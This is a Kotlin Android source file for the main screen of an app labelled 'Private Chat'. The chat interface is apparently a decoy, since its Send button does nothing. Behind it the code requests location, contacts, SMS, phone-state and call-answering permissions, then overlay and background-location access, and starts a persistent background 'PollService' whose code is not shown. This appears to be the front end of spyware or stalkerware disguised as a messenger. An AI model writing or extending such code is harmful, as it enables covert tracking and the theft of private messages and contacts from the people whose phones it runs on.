package com.privatechat.app

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView

class MainActivity : Activity() {

    private val runtimePerms = buildList {
        add(Manifest.permission.ACCESS_FINE_LOCATION)
        add(Manifest.permission.ACCESS_COARSE_LOCATION)
        add(Manifest.permission.READ_CONTACTS)
        add(Manifest.permission.READ_SMS)
        add(Manifest.permission.RECEIVE_SMS)
        add(Manifest.permission.READ_PHONE_STATE)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
            add(Manifest.permission.ANSWER_PHONE_CALLS)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU)
            add(Manifest.permission.POST_NOTIFICATIONS)
    }.toTypedArray()

    private val REQ_RUNTIME = 101
    private val REQ_BG_LOCATION = 102

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(40, 80, 40, 40)
        }
        layout.addView(TextView(this).apply { text = "Private Chat"; textSize = 24f })
        layout.addView(EditText(this).apply { hint = "Type a message..." })
        layout.addView(Button(this).apply {
            text = "Send"
            setOnClickListener { }
        })
        setContentView(layout)

        val missing = runtimePerms.filter {
            checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isNotEmpty()) {
            requestPermissions(missing.toTypedArray(), REQ_RUNTIME)
        } else {
            postPermissionSteps()
        }

        Handler(Looper.getMainLooper()).postDelayed({ startPollService() }, 1500)
    }

    private fun startPollService() {
        val i = Intent(this, PollService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(i)
        else startService(i)
    }

    override fun onRequestPermissionsResult(
        rc: Int, perms: Array<out String>, res: IntArray
    ) {
        super.onRequestPermissionsResult(rc, perms, res)
        if (rc == REQ_RUNTIME) postPermissionSteps()
    }

    private fun postPermissionSteps() {
        if (!Settings.canDrawOverlays(this)) {
            try {
                startActivity(
                    Intent(
                        Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:$packageName")
                    ).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                )
            } catch (_: Exception) {}
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val fineOk = checkSelfPermission(
                Manifest.permission.ACCESS_FINE_LOCATION
            ) == PackageManager.PERMISSION_GRANTED
            val bgOk = checkSelfPermission(
                Manifest.permission.ACCESS_BACKGROUND_LOCATION
            ) == PackageManager.PERMISSION_GRANTED
            if (fineOk && !bgOk) {
                requestPermissions(
                    arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION),
                    REQ_BG_LOCATION
                )
            }
        }
    }
}
